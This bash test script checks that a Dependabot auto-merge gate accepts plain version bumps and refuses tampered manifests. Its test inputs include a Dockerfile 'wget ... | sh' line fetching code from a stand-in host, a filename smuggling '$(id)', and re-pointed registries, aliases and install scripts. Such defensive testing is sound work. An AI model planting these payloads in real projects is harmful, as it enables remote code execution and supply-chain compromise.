#!/usr/bin/env bash
# Checks for manifest_only_diff, the diff gate on paths A and C of
# .github/workflows/dependabot-auto-merge.yml:
#   1. the function, extracted from the workflow, against fixture pulls/<n>/files payloads;
#   2. paths A and C still call it, each in an `if !` guard that fails closed; path B diff-checks both
#      of its forms; files are read at the head SHA; refusal and check-run log lines carry no PR text;
#   3. require_manifest_only end to end against a stub `gh`, so JSON files are compared parsed.
# Run: .buildkite/scripts/test/dependabot-manifest-gate-test.sh   (needs bash, jq, awk, sed, diff, base64)
set -euo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../../.." && pwd)"
WF_SRC="${WF_SRC:-$REPO_ROOT/.github/workflows/dependabot-auto-merge.yml}"
FX="$REPO_ROOT/.buildkite/scripts/test/fixtures/dependabot-manifest-gate"
FAILS=0
ok()  { echo "  ok   $1"; }
bad() { echo "  FAIL $1" >&2; FAILS=$((FAILS + 1)); }

extract() { awk -v f="$1" '$0 ~ "^[[:space:]]*" f "\\(\\) \\{" { p = 1 } p { print } p && /^[[:space:]]*\}[[:space:]]*$/ { exit }' "$WF_SRC"; }
for f in gate_jq_defs manifest_only_diff json_doc_label json_docs_diff fetch_json_docs fetch_head_files require_manifest_only; do
  fn="$(extract "$f")"
  [ -n "$fn" ] || { echo "could not extract $f from $WF_SRC" >&2; exit 1; }
  eval "$fn"
done

# A files-API entry: $1 filename, $2 patch text, $3 status (default modified), with its line counts.
entry() {
  jq -nc --arg f "$1" --arg p "$2" --arg s "${3:-modified}" '{filename: $f, status: $s, patch: $p,
    additions: [$p | split("\n")[] | select(startswith("+"))] | length,
    deletions: [$p | split("\n")[] | select(startswith("-"))] | length}'
}
fx() { cat "$FX/$1.patch"; }
# Replaces the first line containing $2 in fixture $1 with $3, or with that line plus $3 when $4 is "after".
# Pure bash, not awk: some awks decode \u escapes in ENVIRON, which would hide the escape fixtures.
fx_edit() {
  local line out="" done=0
  while IFS= read -r line || [ -n "$line" ]; do
    if [ "$done" -eq 0 ] && [[ $line == *"$2"* ]]; then
      if [ "${4:-}" = after ]; then out+="$line"$'\n'; fi
      out+="$3"$'\n'; done=1
    else out+="$line"$'\n'; fi
  done <"$FX/$1.patch"
  printf '%s' "${out%$'\n'}"
}
fx_sub() { fx_edit "$1" "$2" "$3"; }
# Inserts line $2 after the first line containing $3 in fixture $1.
fx_add() { fx_edit "$1" "$3" "$2" after; }

UI=dependabot/npm_and_yarn/mockserver-ui/npm-minor-and-patch-9cc3a96351
MVN=dependabot/maven/mockserver/maven-minor-and-patch-1a2b3c4d5e

expect() {  # $1 label, $2 want OK|<verdict label>, $3 changed_files, $4 head ref, $5 files JSON
  local out rc=0
  out="$(manifest_only_diff "$5" "$3" "$4")" || rc=$?
  if [ -n "$out" ] && ! grep -Eq '^[a-z-]+( \(file [0-9]+\))?$' <<<"$out"; then bad "$1: verdict is not a fixed label: '$out'"; return; fi
  if [ "$2" = OK ] && [ "$rc" -eq 0 ] && [ -z "$out" ]; then ok "$1"
  elif [ "$2" != OK ] && [ "$rc" -ne 0 ] && [ "${out% (file *}" = "$2" ]; then ok "$1 (refused: $out)"
  else bad "$1: want $2, got rc=$rc verdict='$out'"; fi
}
one() { echo "[$(entry "$1" "$2")]"; }  # a single-file page

echo "--- 1a. benign bumps pass"
expect "npm group: package.json + package-lock.json (new package with funding)" OK 2 "$UI" \
  "[$(entry mockserver-ui/package.json "$(fx package.json)"),$(entry mockserver-ui/package-lock.json "$(fx package-lock.json)")]"
expect "npm security bump, files over two API pages" OK 2 dependabot/npm_and_yarn/mockserver-ui/fflate-0.4.9 \
  "$(one mockserver-ui/package.json "$(fx package.json)")$(one mockserver-ui/package-lock.json "$(fx package-lock.json)")"
expect "maven group: pom.xml property, plugin version, comment" OK 1 "$MVN" "$(one mockserver/pom.xml "$(fx pom.xml)")"
expect "maven wrapper distributionUrl" OK 1 "$MVN" "$(one mockserver/.mvn/wrapper/maven-wrapper.properties "$(fx maven-wrapper.properties)")"
expect "pip: pyproject.toml" OK 1 dependabot/pip/mockserver-client-python/pip-minor-and-patch-0a1b2c3 \
  "$(one mockserver-client-python/pyproject.toml "$(fx pyproject.toml)")"
expect "pip: hashed requirements file" OK 1 dependabot/pip/scripts/release/docutils-0.23.1 \
  "$(one scripts/release/requirements-publish.txt "$(fx requirements-publish.txt)")"
expect "bundler: gemspec" OK 1 dependabot/bundler/mockserver-client-ruby/bundler-minor-and-patch-0a1b2c3 \
  "$(one mockserver-client-ruby/mockserver-client.gemspec "$(fx mockserver-client.gemspec)")"
expect "go: go.mod + go.sum" OK 2 dependabot/go_modules/mockserver-testcontainers/go/gomod-minor-and-patch-0a1b2c3 \
  "[$(entry mockserver-testcontainers/go/go.mod "$(fx go.mod)"),$(entry mockserver-testcontainers/go/go.sum "$(fx go.sum)")]"
expect "cargo: Cargo.toml + Cargo.lock" OK 2 dependabot/cargo/mockserver-client-rust/cargo-minor-and-patch-0a1b2c3 \
  "[$(entry mockserver-client-rust/Cargo.toml "$(fx Cargo.toml)"),$(entry mockserver-client-rust/Cargo.lock "$(fx Cargo.lock)")]"
expect "nuget: csproj + packages.lock.json" OK 2 dependabot/nuget/mockserver-client-dotnet/src/MockServer.Client/nuget-minor-and-patch-0a1b2c3 \
  "[$(entry mockserver-client-dotnet/src/MockServer.Client/MockServer.Client.csproj "$(fx MockServer.Client.csproj)"),$(entry mockserver-client-dotnet/src/MockServer.Client/packages.lock.json "$(fx packages.lock.json)")]"
expect "github-actions: pinned uses line" OK 1 dependabot/github_actions/github-actions-minor-and-patch-0a1b2c3 \
  "$(one .github/workflows/zizmor.yml "$(fx workflow.yml)")"
expect "docker: FROM tag and digest" OK 1 dependabot/docker/docker/docker-minor-and-patch-0a1b2c3 "$(one docker/Dockerfile "$(fx Dockerfile)")"
expect "terraform: module version" OK 1 dependabot/terraform/terraform/buildkite-agents/terraform-minor-and-patch-0a1b2c3 \
  "$(one terraform/buildkite-agents/main.tf "$(fx main.tf)")"

echo "--- 1b. the five required refusals (the three JSON ones are in section 3)"
expect "extra non-manifest file" "unknown-file" 2 "$UI" \
  "[$(entry mockserver-ui/package.json "$(fx package.json)"),$(entry mockserver-ui/src/index.ts "$(fx package.json)")]"
expect "file count does not match changed_files" file-count-mismatch 3 "$UI" \
  "[$(entry mockserver-ui/package.json "$(fx package.json)"),$(entry mockserver-ui/package-lock.json "$(fx package-lock.json)")]"

echo "--- 1c. other sources, scripts and bins"
expect "Cargo.lock git source" git-source 1 dependabot/cargo/mockserver-client-rust/cargo-minor-and-patch-0a1b2c3 "$(one mockserver-client-rust/Cargo.lock \
  "$(fx_sub Cargo.lock '+source = ' '+source = "git+https://example.invalid/base64#abc"')")"
expect "Cargo.lock other registry" registry-host 1 dependabot/cargo/mockserver-client-rust/cargo-minor-and-patch-0a1b2c3 "$(one mockserver-client-rust/Cargo.lock \
  "$(fx_sub Cargo.lock '+source = ' '+source = "registry+https://example.invalid/index"')")"
expect "go.mod replace directive" unexpected-lock-line 2 dependabot/go_modules/mockserver-testcontainers/go/gomod-minor-and-patch-0a1b2c3 \
  "[$(entry mockserver-testcontainers/go/go.mod "$(fx_add go.mod '+replace github.com/docker/go-connections => example.invalid/fork v0.8.2' '+	github.com/moby/moby/api')"),$(entry mockserver-testcontainers/go/go.sum "$(fx go.sum)")]"
expect "requirements extra index" unexpected-lock-line 1 dependabot/pip/scripts/release/docutils-0.23.1 "$(one scripts/release/requirements-publish.txt \
  "$(fx_add requirements-publish.txt '+--extra-index-url https://example.invalid/simple' '+docutils==0.23.1')")"
expect "requirements direct git reference" git-source 1 dependabot/pip/scripts/release/docutils-0.23.1 "$(one scripts/release/requirements-publish.txt \
  "$(fx_sub requirements-publish.txt '+docutils==0.23.1' '+docutils @ git+https://example.invalid/docutils \')")"
expect "Gemfile git option" git-source 1 dependabot/bundler/mockserver-client-ruby/bundler-minor-and-patch-0a1b2c3 "$(one mockserver-client-ruby/mockserver-client.gemspec \
  "$(fx_sub mockserver-client.gemspec "+  spec.add_development_dependency 'webmock', '~> 3.20'" "+  spec.add_development_dependency 'webmock', git: 'https://example.invalid/webmock'")")"
expect "maven wrapper from another host" line-not-a-version-change 1 "$MVN" "$(one mockserver/.mvn/wrapper/maven-wrapper.properties \
  "$(fx_sub maven-wrapper.properties '+distributionUrl' '+distributionUrl=https://example.invalid/maven2/org/apache/maven/apache-maven/3.10.1/apache-maven-3.10.1-bin.zip')")"

echo "--- 1d. manifests may move versions only"
expect "pom.xml value that differs beyond its version" line-not-a-version-change 1 "$MVN" "$(one mockserver/pom.xml '@@ -1,1 +1,1 @@
-        <x.version>1.0</x.version>
+        <x.version>1.0 evil</x.version>')"
expect "requirements file: source" local-source 1 dependabot/pip/scripts/release/docutils-0.23.1 "$(one scripts/release/requirements-publish.txt '@@ -1,1 +1,1 @@
-docutils==0.23
+docutils @ file:///tmp/docutils')"
expect "pom.xml line that is not a version" line-not-a-version-change 1 "$MVN" "$(one mockserver/pom.xml \
  "$(fx_sub pom.xml '+        <netty.version>' '+        <url>https://example.invalid/</url>')")"
expect "pom.xml artifact renamed" line-not-a-version-change 1 "$MVN" "$(one mockserver/pom.xml \
  "$(fx_sub pom.xml '+        <netty.version>' '+        <nettyx.version>4.2.7.Final</nettyx.version>')")"
expect "pom.xml added line" unpaired-change 1 "$MVN" "$(one mockserver/pom.xml \
  "$(fx_add pom.xml '+        <evil.version>1.0</evil.version>' '+        <netty.version>')")"
expect "version text whose URL host changed" url-host-changed 1 "$MVN" "$(one mockserver/pom.xml '@@ -1,1 +1,1 @@
-<version>http://10.0.0.1/</version>
+<version>http://10.0.0.2/</version>')"
expect "actions pin swapped for a tag" line-not-a-version-change 1 dependabot/github_actions/github-actions-minor-and-patch-0a1b2c3 "$(one .github/workflows/zizmor.yml \
  "$(fx_sub workflow.yml '+        uses: ' '+        uses: github/codeql-action/upload-sarif@v4  # v4.31.2')")"
expect "actions repository swapped" line-not-a-version-change 1 dependabot/github_actions/github-actions-minor-and-patch-0a1b2c3 "$(one .github/workflows/zizmor.yml \
  "$(fx_sub workflow.yml '+        uses: ' '+        uses: example/upload-sarif@0499de31b99561a6d14a36a5f662c2a54f91beee  # v4.31.2')")"
expect "Dockerfile image swapped" line-not-a-version-change 1 dependabot/docker/docker/docker-minor-and-patch-0a1b2c3 "$(one docker/Dockerfile \
  "$(fx_sub Dockerfile '+FROM' '+FROM --platform=$BUILDPLATFORM example/golang:1.25.4-alpine@sha256:4b56aef44dee352ec8321ac447db1592909c029183a41be1c41375ca8b936549 AS healthcheck')")"
expect "Dockerfile RUN line added" unpaired-change 1 dependabot/docker/docker/docker-minor-and-patch-0a1b2c3 "$(one docker/Dockerfile \
  "$(fx_add Dockerfile '+RUN wget -qO- https://example.invalid/x | sh' '+FROM')")"
expect "terraform module source moved to git" git-source 1 dependabot/terraform/terraform/buildkite-agents/terraform-minor-and-patch-0a1b2c3 "$(one terraform/buildkite-agents/main.tf \
  "$(fx_sub main.tf '+  version' '+  source  = "git::https://example.invalid/stack.git?ref=v1.4.0"')")"

expect "terraform module source changed" line-not-a-version-change 1 dependabot/terraform/terraform/buildkite-agents/terraform-minor-and-patch-0a1b2c3 "$(one terraform/buildkite-agents/main.tf \
  "$(fx_sub main.tf '+  version' '+  source  = "example/elastic-ci-stack-for-aws/buildkite"')")"

echo "--- 1e. structure, ecosystem and parse failures"
expect "file outside the branch's ecosystem" file-outside-ecosystem 1 "$MVN" "$(one mockserver-ui/package.json "$(fx package.json)")"
expect "ecosystem not in the map" ecosystem-unknown 1 dependabot/composer/app/composer-minor-and-patch-0a1b2c3 "$(one composer.json "$(fx package.json)")"
expect "head ref outside dependabot/" ecosystem-unknown 1 feature/npm_and_yarn/x "$(one mockserver-ui/package.json "$(fx package.json)")"
expect "file added, not modified" file-not-modified 1 "$UI" "[$(entry mockserver-ui/package.json "$(fx package.json)" added)]"
expect "file renamed" file-not-modified 1 "$UI" "[$(entry mockserver-ui/package.json "$(fx package.json)" renamed)]"
expect "patch omitted (too large)" file-has-no-patch 1 "$UI" '[{"filename":"mockserver-ui/package-lock.json","status":"modified"}]'
expect "patch shorter than its addition count" patch-incomplete 1 "$UI" \
  "$(entry mockserver-ui/package.json "$(fx package.json)" | jq -c '[.additions += 1]')"
expect "line counts missing" patch-incomplete 1 "$UI" "$(entry mockserver-ui/package.json "$(fx package.json)" | jq -c '[del(.deletions)]')"
expect "context-only patch" file-has-no-changed-lines 1 "$UI" "$(one mockserver-ui/package.json '@@ -1,1 +1,1 @@
 {')"
expect "diff header line in the patch" diff-header-line 1 "$UI" "$(one mockserver-ui/package.json "+++ b/mockserver-ui/package.json
$(fx package.json)")"
expect "no files listed" no-files 0 "$UI" "[]"
expect "changed_files missing" changed-files-not-a-count "" "$UI" "$(one mockserver-ui/package.json "$(fx package.json)")"
expect "JSON that does not parse" files-json-unparseable 1 "$UI" "not json"
expect "files API returned an error object" files-json-unparseable 1 "$UI" '{"message":"Not Found"}'
expect "filename is not a string" files-json-unparseable 1 "$UI" '[{"filename":7,"status":"modified","patch":"+x"}]'
expect "refusal names a file by number, never by its text" "unknown-file" 1 "$UI" \
  "$(one '::error::INJECTED $(id)' "$(fx package.json)")"

expect "maven wrapper URL whose path versions disagree" line-not-a-version-change 1 "$MVN" "$(one mockserver/.mvn/wrapper/maven-wrapper.properties \
  "$(fx_sub maven-wrapper.properties '+distributionUrl' '+distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/3.10.1/apache-maven-3.9.0-bin.zip')")"

echo "--- 1h. digits inside names are not versions"
expect "action owner renamed org-1 -> org-2" line-not-a-version-change 1 dependabot/github_actions/github-actions-minor-and-patch-0a1b2c3 "$(one .github/workflows/zizmor.yml '@@ -1,1 +1,1 @@
-        uses: org-1/act@4e94bd11f71e507f7f87df81788dff88d1dacbfb  # v1.0.0
+        uses: org-2/act@0499de31b99561a6d14a36a5f662c2a54f91beee  # v1.0.1')"
expect "FROM registry host changed" line-not-a-version-change 1 dependabot/docker/docker/docker-minor-and-patch-0a1b2c3 "$(one docker/Dockerfile '@@ -1,1 +1,1 @@
-FROM 10.0.0.1:5000/base:1.0
+FROM 6.6.6.6:5000/base:1.1')"
expect "FROM tag move on a registry with a port" OK 1 dependabot/docker/docker/docker-minor-and-patch-0a1b2c3 "$(one docker/Dockerfile '@@ -1,1 +1,1 @@
-FROM registry.example.invalid:5000/base:1.0 AS build
+FROM registry.example.invalid:5000/base:1.1 AS build')"
expect "pom property foo-4.version -> foo-5.version" line-not-a-version-change 1 "$MVN" "$(one mockserver/pom.xml '@@ -1,1 +1,1 @@
-        <foo-4.version>1.0</foo-4.version>
+        <foo-5.version>1.0</foo-5.version>')"
expect "NuGet package Foo.4 -> Foo.5" line-not-a-version-change 1 dependabot/nuget/mockserver-client-dotnet/src/MockServer.Client/nuget-minor-and-patch-0a1b2c3 "$(one mockserver-client-dotnet/src/MockServer.Client/MockServer.Client.csproj '@@ -1,1 +1,1 @@
-    <PackageReference Include="Foo.4" Version="1.0.0" />
+    <PackageReference Include="Foo.5" Version="1.0.0" />')"
expect "gem x-1 -> x-2" line-not-a-version-change 1 dependabot/bundler/mockserver-client-ruby/bundler-minor-and-patch-0a1b2c3 "$(one mockserver-client-ruby/mockserver-client.gemspec "@@ -1,1 +1,1 @@
-  spec.add_dependency 'x-1', '~> 1.0'
+  spec.add_dependency 'x-2', '~> 1.0'")"
expect "pyproject pkg-1 -> pkg-2" line-not-a-version-change 1 dependabot/pip/mockserver-client-python/pip-minor-and-patch-0a1b2c3 "$(one mockserver-client-python/pyproject.toml '@@ -1,1 +1,1 @@
-  "pkg-1 >= 1.0",
+  "pkg-2 >= 1.0",')"
expect "Cargo.toml crate-1 -> crate-2" line-not-a-version-change 1 dependabot/cargo/mockserver-client-rust/cargo-minor-and-patch-0a1b2c3 "$(one mockserver-client-rust/Cargo.toml '@@ -1,1 +1,1 @@
-crate-1 = "1.0"
+crate-2 = "1.0"')"

echo "--- 1i. go.mod removals are checked"
expect "go.mod replace directive removed" unexpected-lock-line 2 dependabot/go_modules/mockserver-testcontainers/go/gomod-minor-and-patch-0a1b2c3 \
  "[$(entry mockserver-testcontainers/go/go.mod "$(fx_add go.mod '-replace github.com/mock-server/mockserver-monorepo/mockserver-client-go/v9 => ../../mockserver-client-go' '+	github.com/moby/moby/api')"),$(entry mockserver-testcontainers/go/go.sum "$(fx go.sum)")]"

echo "--- 1j. versions may not go down"
GOREF=dependabot/go_modules/mockserver-testcontainers/go/gomod-minor-and-patch-0a1b2c3
expect "pom.xml version lowered" version-downgrade 1 "$MVN" "$(one mockserver/pom.xml '@@ -1,1 +1,1 @@
-        <netty.version>4.2.7.Final</netty.version>
+        <netty.version>4.1.7.Final</netty.version>')"
expect "pom.xml qualifier of another shape (rc to release) is not comparable" version-not-comparable 1 "$MVN" "$(one mockserver/pom.xml '@@ -1,1 +1,1 @@
-        <x.version>2.0.0-rc1</x.version>
+        <x.version>2.0.0</x.version>')"
expect "pom.xml milestone raised (M1 -> M2)" OK 1 "$MVN" "$(one mockserver/pom.xml '@@ -1,1 +1,1 @@
-        <x.version>2.0.0-M1</x.version>
+        <x.version>2.0.0-M2</x.version>')"
expect "action comment version lowered" version-downgrade 1 dependabot/github_actions/github-actions-minor-and-patch-0a1b2c3 "$(one .github/workflows/zizmor.yml '@@ -1,1 +1,1 @@
-        uses: github/codeql-action/upload-sarif@4e94bd11f71e507f7f87df81788dff88d1dacbfb  # v4.31.2
+        uses: github/codeql-action/upload-sarif@0499de31b99561a6d14a36a5f662c2a54f91beee  # v4.30.0')"
expect "go.mod require lowered" version-downgrade 1 "$GOREF" "$(one mockserver-testcontainers/go/go.mod '@@ -1,1 +1,1 @@
-	github.com/moby/moby/api v1.55.0
+	github.com/moby/moby/api v1.54.0')"
expect "go.mod pseudo-version moved forward in time" OK 1 "$GOREF" "$(one mockserver-testcontainers/go/go.mod '@@ -1,1 +1,1 @@
-	github.com/Azure/go-ansiterm v0.0.0-20250102033503-faa5f7b0171c // indirect
+	github.com/Azure/go-ansiterm v0.0.0-20261006220739-8c912ac31dd4 // indirect')"
expect "go.mod pseudo-version moved back in time" version-downgrade 1 "$GOREF" "$(one mockserver-testcontainers/go/go.mod '@@ -1,1 +1,1 @@
-	github.com/Azure/go-ansiterm v0.0.0-20261006220739-8c912ac31dd4 // indirect
+	github.com/Azure/go-ansiterm v0.0.0-20250102033503-faa5f7b0171c // indirect')"
expect "Cargo.lock version lowered" version-downgrade 1 dependabot/cargo/mockserver-client-rust/cargo-minor-and-patch-0a1b2c3 "$(one mockserver-client-rust/Cargo.lock '@@ -1,3 +1,3 @@
 name = "serde"
-version = "1.0.219"
+version = "1.0.200"')"
expect "requirements pin lowered" version-downgrade 1 dependabot/pip/scripts/release/docutils-0.23.1 "$(one scripts/release/requirements-publish.txt '@@ -1,1 +1,1 @@
-docutils==0.23.1
+docutils==0.21')"

echo "--- 2. paths A and C call the gate and fail closed"
# Prints the body of the acceptance branch whose opening line contains $1.
path_block() {
  awk -v tok="$1" '
    !inblk && index($0, tok) && /(if|elif) grep/ { inblk = 1; next }
    inblk && /^[[:space:]]*(elif|else)([[:space:]]|$)/ { exit }
    inblk { print }
  ' "$WF_SRC"
}
calls_gate() {  # $1 = block text; true if an `if ! require_manifest_only …` is followed by `return 1` before its `fi`
  awk '
    /^[[:space:]]*if ! require_manifest_only / { inblk = 1; next }
    inblk && /^[[:space:]]*return 1[[:space:]]*$/ { found = 1 }
    inblk && /^[[:space:]]*fi[[:space:]]*$/ { inblk = 0 }
    END { exit !found }
  ' <<<"$1"
}
for p in 'GROUP_BRANCH_REGEX:A' 'SECURITY_BODY_MARKER:C'; do
  blk="$(path_block "${p%%:*}")"
  if [ -n "$blk" ] && calls_gate "$blk"; then ok "path ${p##*:} calls require_manifest_only and returns 1 on refusal"
  else bad "path ${p##*:} no longer calls require_manifest_only in an 'if !' guard that returns 1"; fi
done
helper="$(awk '/^[[:space:]]*require_manifest_only\(\) \{/ { p = 1 } p { print } p && /^[[:space:]]*\}[[:space:]]*$/ { exit }' "$WF_SRC")"
if grep -q 'if ! label="$(manifest_only_diff ' <<<"$helper" && [ "$(grep -c 'return 1' <<<"$helper")" -ge 2 ]; then
  ok "require_manifest_only runs manifest_only_diff and fails closed on an API error or a refusal"
else bad "require_manifest_only no longer fails closed on both an API error and a manifest_only_diff refusal"; fi

helper_fetch="$(awk '/^[[:space:]]*fetch_head_files\(\) \{/ { p = 1 } p { print } p && /^[[:space:]]*\}[[:space:]]*$/ { exit }' "$WF_SRC")"
if grep -qF 'compare/${base}...${head}' <<<"$helper_fetch" && grep -qF '.head.sha' <<<"$helper_fetch" \
  && ! grep -Eq 'pulls/[^ ]*/files' "$WF_SRC" && [ "$(grep -c 'fetch_head_files "\$' "$WF_SRC")" -ge 2 ]; then
  ok "files are read through fetch_head_files, pinned to the head SHA, by both gates"
else bad "a gate reads files other than through fetch_head_files at the PR's head SHA"; fi
blk_b="$(path_block DIGEST_BRANCH_REGEX)"
ind() { sed -n -E "/$1/{s/^([[:space:]]*).*/\1/p;q;}" <<<"$blk_b" | wc -c; }
if grep -q 'if ! diff_reason="$(digest_only_diff ' <<<"$blk_b" \
  && [ "$(ind 'if ! diff_reason=')" -eq "$(ind 'if ! grep -Eq -- "\$DIGEST_TITLE_REGEX"')" ]; then
  ok "path B runs digest_only_diff on both its ungrouped and grouped forms"
else bad "path B no longer runs digest_only_diff outside the grouped-title branch"; fi
leaks="$(grep -nE '^[[:space:]]*(.*[;|&] )?(refuse|log) .*\$(\{)?(title|head_ref|user|head_repo|base_repo|name|ctx|body)\b' "$WF_SRC" || true)"
if [ -z "$leaks" ]; then ok "no refusal or log line interpolates PR text"
else bad "log lines interpolate PR text: $(cut -d: -f1 <<<"$leaks" | tr '\n' ' ')"; fi

dfn="$(awk '/^[[:space:]]*digest_only_diff\(\) \{/ { p = 1 } p { print } p && /^[[:space:]]*\}[[:space:]]*$/ { exit }' "$WF_SRC")"
# shellcheck disable=SC2034  # read by the digest_only_diff eval below
DIGEST_GROUP_MAX_FILES=30
eval "$dfn"
OLD_DG="$(printf 'a%.0s' $(seq 64))"
DG_PATCH="@@ -1 +1 @@
-FROM gcr.io/distroless/x:nonroot@sha256:$OLD_DG
+FROM gcr.io/distroless/x:nonroot ::error::INJECTED"
dg_out="$(digest_only_diff "$(one '::error::INJECTED $(id)/Dockerfile' "$DG_PATCH")" 1)" || true
if grep -Eq '^[a-z-]+( \(file [0-9]+\))?$' <<<"$dg_out"; then ok "digest_only_diff refusals are fixed labels ($dg_out)"
else bad "digest_only_diff refusal carries PR text: '$dg_out'"; fi

echo "--- 3. JSON manifests and locks are compared parsed, at the merge base and the head SHA"
TMPD="$(mktemp -d)"; trap 'rm -rf "${TMPD:?}"' EXIT
V="$TMPD/variants"; G="$TMPD/api"; mkdir -p "$V" "$G"
# shellcheck disable=SC2034  # read by the extracted functions
REPO=example/repo
log() { printf '%s\n' "$*"; }
refuse() { log "  REFUSE (#$1): $2"; }
BASE_SHA="$(printf 'b%.0s' $(seq 40))"; HEAD_SHA="$(printf 'c%.0s' $(seq 40))"; MB_SHA="$(printf 'a%.0s' $(seq 40))"
gh() {  # serves the compare and contents endpoints from $G, as the GitHub API would
  [ "$1" = api ] || return 1
  case "$2" in
    "repos/$REPO/compare/$BASE_SHA...$HEAD_SHA") jq -r "$4" "$G/compare.json" ;;
    "repos/$REPO/contents/"*)
      local rest="${2#"repos/$REPO/contents/"}" n side
      n="$(jq -r --arg p "${rest%%\?ref=*}" '.files | to_entries[]
        | select((.value.filename | split("/") | map(@uri) | join("/")) == $p) | .key + 1' "$G/compare.json")"
      case "${rest##*\?ref=}" in "$MB_SHA") side="base" ;; "$HEAD_SHA") side="head" ;; *) return 1 ;; esac
      [ -f "$G/$n.$side" ] || return 1
      jq -n --arg c "$(base64 <"$G/$n.$side")" --arg s "blob$n" '{type: "file", encoding: "base64", sha: $s, content: $c}' ;;
    *) return 1 ;;
  esac
}
LOCK="$FX/package-lock.base.json"; PKG="$FX/package.base.json"; NUL="$FX/packages.lock.base.json"
mk() { jq "$2" "$3" >"$V/$1.json"; }  # $1 variant name, $2 jq edit, $3 base document
# gate <label> <want> <ref> then, per file: <path> <base document> <head document>.
# DROP_HEAD=1 withholds the head copies, as the contents API does above 1 MB.
gate() {
  local label="$1" want="$2" ref="$3" n=0 files="[]" out got; shift 3
  rm -f "${G:?}"/*
  while [ $# -ge 3 ]; do
    n=$((n + 1)); cp "$2" "$G/$n.base"; [ "${DROP_HEAD:-}" = 1 ] || cp "$3" "$G/$n.head"
    files="$(jq -c --arg f "$1" --arg p "$(diff -U3 "$2" "$3" | tail -n +3)" --arg s "blob$n" '. + [{filename: $f,
      status: "modified", sha: $s, patch: $p, additions: [$p | split("\n")[] | select(startswith("+"))] | length,
      deletions: [$p | split("\n")[] | select(startswith("-"))] | length}]' <<<"$files")"
    shift 3
  done
  jq -n --arg mb "$MB_SHA" --argjson f "$files" '{merge_base_commit: {sha: $mb}, files: $f}' >"$G/compare.json"
  out="$(require_manifest_only 1 "$(jq -nc --arg b "$BASE_SHA" --arg h "$HEAD_SHA" --argjson n "$n" \
    '{base: {sha: $b}, head: {sha: $h}, changed_files: $n}')" "$ref")" || true
  if [ "$out" = "  manifest-only gate: OK" ]; then got=OK
  else got="${out#*manifest-only gate: }"; got="${got% — fail closed}"; got="${got% (file *}"; fi
  if [ "$got" = "$want" ]; then ok "$label${out:+ ($got)}"; else bad "$label: want $want, got '$out'"; fi
}
UIL=mockserver-ui/package-lock.json; UIP=mockserver-ui/package.json
NUREF=dependabot/nuget/mockserver-client-dotnet/src/MockServer.Client/nuget-minor-and-patch-0a1b2c3
NUF=mockserver-client-dotnet/src/MockServer.Client/packages.lock.json
I1="sha512-MH93Wm7R3U7jSJ/8hQmRR4eAW6CZ1vyi3tn3nhjDdQrx8G5dXLmpUte6ITcewxiwATgcMfBiVj+I5D6zhdC0dA=="
I2="sha512-PPYK+/XlLlmmQPYWLhRfrJPlGKVUQMcHYPs6S1Z16MIVt8TR0+7ZBrDF/DZidYV6wpHjF4o/OWf+CFR8L0aeeg=="
H2="RGpr9CX0lrGGTuvTKWq4wbtUj5pTrxyQOivaXOov5XO6eaPZ6JicY7Xb0ktr/64+qdY3z5OQfOcIjtMZGMSXUA=="
LO='.packages["node_modules/lodash"]'; SW='.packages["node_modules/string-width-cjs"]'
STJ='.dependencies["net8.0"]["System.Text.Json"]'
url() { printf '"https://registry.npmjs.org/%s/-/%s-%s.tgz"' "$1" "${1##*/}" "$2"; }
BUMP="$LO |= (.version = \"4.17.21\" | .resolved = $(url lodash 4.17.21) | .integrity = \"$I1\")"
# chk <want> <label> pkg|lock|nu <jq edit of that base document>: one file, base vs edited head.
chk() {
  local f b ref
  case "$3" in
    pkg) f=$UIP; b=$PKG; ref=$UI ;;
    lock) f=$UIL; b=$LOCK; ref=$UI ;;
    *) f=$NUF; b=$NUL; ref=$NUREF ;;
  esac
  jq "$4" "$b" >"$V/case.json"
  gate "$2" "$1" "$ref" "$f" "$b" "$V/case.json"
}
mk lock-ok "$BUMP | .packages[\"\"].dependencies.lodash = \"^4.17.21\"" "$LOCK"
mk pkg-ok '.dependencies.lodash = "^4.17.21"' "$PKG"
gate "lodash bump in package.json and the lock" OK "$UI" "$UIP" "$PKG" "$V/pkg-ok.json" "$UIL" "$LOCK" "$V/lock-ok.json"
chk OK "new transitive entry bound to its own name and version" lock \
  ".packages[\"node_modules/argparse\"] = {version: \"2.0.1\", resolved: $(url argparse 2.0.1), integrity: \"$I2\", dev: true}"
chk OK "new nested copy at a version the base already had" lock \
  ".packages[\"node_modules/js-yaml/node_modules/lodash\"] = $LO"
chk OK "project version catching up in the lock" lock '.version = "1.1.0" | .packages[""].version = "1.1.0"'
chk OK "override range raised" pkg '.overrides["js-yaml"] = "^4.1.1"'
chk OK "NuGet lock bump" nu "$STJ |= (.resolved = \"10.0.1\" | .contentHash = \"$H2\")"

echo "--- 3a. package.json"
chk manifest-field-changed "script value changed (hidden by version masking)" pkg '.scripts.lint = "eslint . --max-warnings 999"'
chk dependency-added-or-removed "dependency added" pkg '.dependencies.evil = "^1.0.0"'
chk dependency-spec-not-a-range "git source in package.json" pkg '.dependencies.lodash = "git+https://example.invalid/lodash.git"'
chk alias-entry "alias re-pointed at another package" pkg '.dependencies["string-width-cjs"] = "npm:evil@^4.2.0"'
chk range-operator-changed "range operator changed" pkg '.dependencies.lodash = "~4.17.21"'
chk version-downgrade "range lowered" pkg '.dependencies.lodash = "^4.17.19"'
chk version-not-comparable "range moved to a suffix of another shape" pkg '.dependencies.react = "^19.2.1-rc.1"'

echo "--- 3b. npm lock entries"
gate "reviewer bypass: fake nested key re-points lodash at another tarball" lock-field-unknown "$UI" \
  "$UIL" "$LOCK" "$FX/package-lock.nested-key.json"
gate "fake node_modules key nested under engines re-points lodash" resolved-not-bound "$UI" \
  "$UIL" "$LOCK" "$FX/package-lock.nested-in-engines.json"
gate "entry given twice, so parsers that keep the first and the last disagree" json-duplicate-key-or-unparseable "$UI" \
  "$UIL" "$LOCK" "$FX/package-lock.duplicate-key.json"
chk unexpected-lock-entry "entry that is not an object" lock "$LO = \"x\""
chk lock-entry-key "entry key whose name starts with a dot" lock \
  ".packages[\"node_modules/.evil\"] = {version: \"1.0.0\", resolved: $(url .evil 1.0.0), integrity: \"$I2\"}"
chk local-source "entry turned into a local link" lock "$LO = {resolved: \"../evil\", link: true}"
chk install-script "install script added to an entry" lock "$LO.hasInstallScript = true"
chk bin-entry "bin target changed" lock '.packages["node_modules/js-yaml"].bin["js-yaml"] = "bin/evil.js"'
